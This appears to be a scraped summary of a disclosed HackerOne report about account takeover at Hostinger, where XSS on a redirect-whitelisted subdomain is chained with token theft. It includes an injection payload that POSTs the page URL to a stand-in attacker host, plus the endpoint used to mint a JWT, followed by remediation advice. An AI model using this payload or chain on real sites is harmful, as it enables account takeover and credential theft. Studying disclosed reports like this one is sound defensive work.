# HackerOne #3081691 - Hostinger: 1-click ATO via auth-token theft on a trusted subdomain
Source: https://hackerone.com/reports/3081691
Reporter: aziz0x48 | Disclosed 2025-06-06 | Severity High (7.5) | bounty (hidden)
Scraped: 2026-11-29

## Bug (subdomain-trust -> token theft -> ATO)
`marketing.hostinger.com` is a subdomain of hostinger.com that is **whitelisted for redirects** by
`auth.hostinger.com` and is hosted by a third party (rankingcoach). It had an HTML/JS injection
(reflected XSS via an unsanitized `redirect_url` param). Chaining:
1. Craft `https://auth.hostinger.com/login/?redirectUrl=https://marketing.hostinger.com/.../
   site_not_published?redirect_url=x"></a><script>fetch('ATTACKER',{method:'POST',body:window.location})
   </script>`.
2. Victim (logged in, or logging in via the same link) is redirected to the whitelisted subdomain,
   where the injected script runs in a hostinger.com-origin-trusted context and exfiltrates the
   victim's auth token (in the URL / page) to the attacker.
3. Attacker uses the stolen auth token to mint a valid JWT for the victim
   (`POST /hpanel/auth/auth-token` with `Origin: https://builder.hostinger.com`) -> full ATO (hPanel,
   website builder, VPS, email, personal data).

## Why it matters for CORS
This is the **"trusted subdomain is the weak link"** pattern that underlies CORS XSS-trust
exploitation (PortSwigger "Exploiting XSS via CORS trust relationships"): a credential/token-bearing
main app that trusts a subdomain (here for redirects + token-bearing flows) is only as secure as the
weakest subdomain. An XSS (or takeover) on any trusted subdomain pivots to reading the main app's
credentialed data / tokens. The program downgraded severity because the victim must be logged in
(attack complexity High), but the reporter noted the token still leaks after a same-link login.

## Pattern / lesson
Enumerate the main app's trusted subdomains (CORS allowlist, redirect allowlist, postMessage trust).
A single XSS / subdomain-takeover there -> steal auth token / API key cross-origin -> ATO. Fix:
remove stale/third-party subdomains from trust lists; don't put tokens where a subdomain XSS can read
them; scope trust tightly. Cross-ref: xss, access-control.
```
